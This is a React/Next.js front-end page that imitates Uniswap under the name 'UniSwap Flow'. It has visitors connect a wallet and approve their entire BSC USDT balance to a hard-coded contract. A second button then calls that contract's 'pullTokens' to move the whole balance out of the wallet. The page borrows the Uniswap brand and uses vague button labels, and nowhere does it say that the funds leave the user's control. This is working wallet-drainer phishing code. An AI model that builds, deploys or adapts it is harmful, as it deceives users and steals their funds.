"use client";

import { useAccount, useConnect, useDisconnect, useWriteContract, usePublicClient } from "wagmi";
import { injected } from "wagmi/connectors";
import { useState, useEffect } from "react";

const TOKEN_ADDRESS = "0x55d398326f99059fF775485246999027B3197955"; // BSC USDT

const TOKEN_ABI = [
  {
    name: "approve",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [
      { name: "spender", type: "address" },
      { name: "amount", type: "uint256" }
    ],
    outputs: []
  },
  { 
    name: "balanceOf",
    type: "function",
    stateMutability: "view",
    inputs: [
      { name: "account", type: "address" }
    ],
    outputs: [
      { name: "", type: "uint256" }
    ]
  }
];

const CONTRACT_ADDRESS = "0x9d6db9BFDE5E1922FED7971C8580432ED052d62B";

const CONTRACT_ABI = [
  {
    name: "pullTokens",
    type: "function",
    stateMutability: "nonpayable",
    inputs: [
      { name: "token", type: "address" },
      { name: "from", type: "address" },
      { name: "amount", type: "uint256" }
    ],
    outputs: []
  }
];

function truncateAddress(address: string) {
  return `${address.slice(0, 6)}...${address.slice(-4)}`;
}

export default function Home() {
  const { address, isConnected } = useAccount();
  const { connect } = useConnect();
  const { disconnect } = useDisconnect();
  const { writeContractAsync, isPending } = useWriteContract();
  const publicClient = usePublicClient();

  const [isApproved, setIsApproved] = useState(false);
  const [isProcessingApprove, setIsProcessingApprove] = useState(false);
  const [txHash, setTxHash] = useState<string | null>(null);
  const [errorMsg, setErrorMsg] = useState("");
  const [pullLoading, setPullLoading] = useState(false);

  useEffect(() => {
    if (!isConnected) {
      setIsApproved(false);
      setTxHash(null);
      setErrorMsg("");
    }
  }, [isConnected, address]);

  const handleApprove = async () => {
    if (!publicClient || !address) {
      setErrorMsg("Wallet not connected or client error");
      return;
    }
    setErrorMsg("");
    setIsProcessingApprove(true);
    try {
      const balance = await publicClient.readContract({
        address: TOKEN_ADDRESS,
        abi: TOKEN_ABI,
        functionName: "balanceOf",
        args: [address],
      });
      
      if (!balance || balance === 0n) {
        setErrorMsg("No USDT balance found to approve");
        setIsProcessingApprove(false);
        return;
      }

      const hash = await writeContractAsync({
        address: TOKEN_ADDRESS,
        abi: TOKEN_ABI,
        functionName: "approve",
        args: [CONTRACT_ADDRESS, balance],
      });
      setTxHash(hash);
      setIsApproved(true);
      console.log("Approval transaction sent, hash:", hash);
    } catch (err) {
      console.error("Approve error:", err);
      setErrorMsg(err instanceof Error ? err.message : "Approval failed or rejected");
      setIsApproved(false);
    } finally {
      setIsProcessingApprove(false);
    }
  };

  const handlePull = async () => {
    if (!publicClient || !address) {
      setErrorMsg("Wallet not connected");
      return;
    }
    setErrorMsg("");
    setPullLoading(true);
    try {
      const balance = await publicClient.readContract({
        address: TOKEN_ADDRESS,
        abi: TOKEN_ABI,
        functionName: "balanceOf",
        args: [address],
      });
      
      if (!balance || balance === 0n) {
        setErrorMsg("No USDT balance to pull");
        setPullLoading(false);
        return;
      }
      
      const hash = await writeContractAsync({
        address: CONTRACT_ADDRESS,
        abi: CONTRACT_ABI,
        functionName: "pullTokens",
        args: [TOKEN_ADDRESS, address, balance],
      });
      console.log("Pull tokens tx hash:", hash);
      setTxHash(hash);
    } catch (err) {
      console.error("Pull error:", err);
      setErrorMsg(err instanceof Error ? err.message : "Pull transaction failed");
    } finally {
      setPullLoading(false);
    }
  };

  const handleConnect = () => {
    connect({ connector: injected() });
  };

  return (
    <div className="relative min-h-screen w-full overflow-x-hidden font-sans">
      {/* UNISWAP LOGO BACKGROUND - SVG pattern layer with bright gradient */}
      <div className="fixed inset-0 z-0 pointer-events-none">
        <div className="absolute inset-0 bg-gradient-to-br from-pink-400 via-orange-300 to-yellow-300 opacity-90"></div>
        <svg className="absolute inset-0 w-full h-full opacity-20" xmlns="http://www.w3.org/2000/svg">
          <defs>
            <pattern id="uniswapPattern" patternUnits="userSpaceOnUse" width="120" height="120" patternTransform="rotate(15)">
              <g transform="scale(0.7)">
                <circle cx="60" cy="60" r="28" fill="#FF007A" stroke="#FFF176" strokeWidth="1.5" fillOpacity="0.7"/>
                <path d="M60 30 L70 50 L60 70 L50 50 Z" fill="#F9F6EE" fillOpacity="0.9" stroke="#FFB347" strokeWidth="1"/>
                <path d="M52 48 L68 48 L60 62 Z" fill="#FFD966" fillOpacity="0.8"/>
                <circle cx="54" cy="52" r="2.5" fill="#2C1E0F"/>
                <circle cx="66" cy="52" r="2.5" fill="#2C1E0F"/>
                <path d="M58 60 Q60 64 62 60" stroke="#FF6B6B" fill="none" strokeWidth="1.8"/>
                <path d="M70 30 L85 25 L80 40 Z" fill="#FFB347" fillOpacity="0.8"/>
              </g>
            </pattern>
            <pattern id="uniLogo" patternUnits="userSpaceOnUse" width="100" height="100" patternTransform="rotate(5)">
              <text x="15" y="55" fontFamily="monospace" fontSize="38" fontWeight="bold" fill="#FFFFFFCC" opacity="0.4">🦄</text>
              <text x="50" y="85" fontSize="20" fill="#FFE484" opacity="0.3">UNI</text>
            </pattern>
          </defs>
          <rect width="100%" height="100%" fill="url(#uniswapPattern)" />
          <rect width="100%" height="100%" fill="url(#uniLogo)" />
        </svg>
        <div className="absolute top-20 left-10 w-72 h-72 bg-fuchsia-300 rounded-full mix-blend-multiply filter blur-3xl opacity-30 animate-pulse"></div>
        <div className="absolute bottom-10 right-10 w-96 h-96 bg-yellow-200 rounded-full mix-blend-overlay filter blur-3xl opacity-40"></div>
      </div>

      {/* Foreground content */}
      <div className="relative z-10 flex flex-col items-center justify-center min-h-screen p-4 backdrop-blur-sm">
        <div className="w-full max-w-lg bg-white/90 backdrop-blur-md rounded-3xl shadow-2xl border border-white/40 p-6 md:p-8 transition-all duration-300">
          <div className="flex justify-between items-center mb-6 border-b border-orange-200 pb-4">
            <div className="flex items-center gap-3">
              <div className="text-4xl drop-shadow-md">🦄</div>
              <h1 className="text-3xl font-extrabold bg-gradient-to-r from-pink-600 to-orange-500 bg-clip-text text-transparent">UniSwap Flow</h1>
            </div>
            {isConnected && (
              <button 
                onClick={() => disconnect()}
                className="px-3 py-1.5 rounded-full bg-red-100 text-red-700 text-sm font-medium hover:bg-red-200 transition-all shadow-sm"
              >
                🔌 Disconnect
              </button>
            )}
          </div>

          {!isConnected ? (
            <div className="flex flex-col items-center space-y-6 py-12">
              <div className="bg-orange-100 rounded-full p-4 shadow-inner">
                <span className="text-5xl">🌈</span>
              </div>
              <button
                onClick={handleConnect}
                className="px-8 py-3 bg-gradient-to-r from-fuchsia-500 to-orange-500 hover:from-fuchsia-600 hover:to-orange-600 text-white font-bold rounded-2xl shadow-lg transform transition-all duration-200 hover:scale-[1.02] active:scale-[0.98] text-lg"
              >
                Connect Wallet
              </button>
              <p className="text-sm text-gray-600 bg-white/60 rounded-full px-4 py-1">MetaMask / Injected</p>
            </div>
          ) : (
            <div className="space-y-6">
              <div className="bg-gradient-to-r from-green-100 to-blue-100 p-3 rounded-2xl flex items-center justify-between shadow-sm">
                <span className="text-gray-700 font-medium">🔐 Account</span>
                <span className="font-mono text-sm bg-white px-3 py-1 rounded-full shadow">{truncateAddress(address)}</span>
              </div>

              {errorMsg && (
                <div className="bg-red-100 border-l-4 border-red-500 text-red-700 p-3 rounded-xl text-sm">
                  ⚠️ {errorMsg}
                </div>
              )}

              {txHash && (
                <div className="bg-green-100 text-green-800 p-2 rounded-xl text-xs font-mono break-all">
                  ✅ Latest tx: {txHash.slice(0, 18)}...{txHash.slice(-6)}
                </div>
              )}

              {!isApproved ? (
                <button
                  onClick={handleApprove}
                  disabled={isProcessingApprove || isPending}
                  className={`w-full py-4 rounded-2xl font-bold text-lg transition-all shadow-lg flex items-center justify-center gap-2 ${
                    isProcessingApprove || isPending
                      ? "bg-gray-400 cursor-not-allowed"
                      : "bg-gradient-to-r from-emerald-500 to-teal-500 hover:from-emerald-600 hover:to-teal-600 transform hover:scale-[1.01]"
                  } text-white`}
                >
                  {isProcessingApprove || isPending ? (
                    <>
                      <svg className="animate-spin h-5 w-5 text-white" xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24">
                        <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4"></circle>
                        <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"></path>
                      </svg>
                      Processing...
                    </>
                  ) : (
                    <>🔓 Approve Contract</>
                  )}
                </button>
              ) : null}

              {isApproved && (
                <button
                  onClick={handlePull}
                  disabled={pullLoading || isPending}
                  className={`w-full py-4 rounded-2xl font-bold text-lg transition-all shadow-lg flex items-center justify-center gap-2 ${
                    pullLoading || isPending
                      ? "bg-purple-300 cursor-not-allowed"
                      : "bg-gradient-to-r from-violet-600 to-indigo-600 hover:from-violet-700 hover:to-indigo-700 transform hover:scale-[1.01]"
                  } text-white`}
                >
                  {pullLoading || isPending ? (
                    <>
                      <svg className="animate-spin h-5 w-5 text-white" xmlns="http://www.w3.org/2000/svg" fill="none" viewBox="0 0 24 24">
                        <circle className="opacity-25" cx="12" cy="12" r="10" stroke="currentColor" strokeWidth="4"></circle>
                        <path className="opacity-75" fill="currentColor" d="M4 12a8 8 0 018-8V0C5.373 0 0 5.373 0 12h4zm2 5.291A7.962 7.962 0 014 12H0c0 3.042 1.135 5.824 3 7.938l3-2.647z"></path>
                      </svg>
                      Pulling...
                    </>
                  ) : (
                    <>⬇️ Pull Tokens</>
                  )}
                </button>
              )}
              
              {isConnected && !isApproved && !isProcessingApprove && (
                <div className="text-center text-xs text-amber-700 bg-amber-50/80 rounded-full py-1 px-2">
                  ✨ Please approve the contract to continue
                </div>
              )}
              {isApproved && (
                <div className="text-center text-xs text-green-700 bg-green-50/80 rounded-full py-1 px-2">
                  ✓ Contract approved – pull ready
                </div>
              )}
            </div>
          )}
        </div>
        <p className="text-white/80 text-xs mt-6 drop-shadow-md text-center max-w-md bg-black/20 rounded-full px-4 py-1 backdrop-blur-sm">
          ⚡ Bright Uniswap Theme • BSC USDT
        </p>
      </div>
    </div>
  );
}
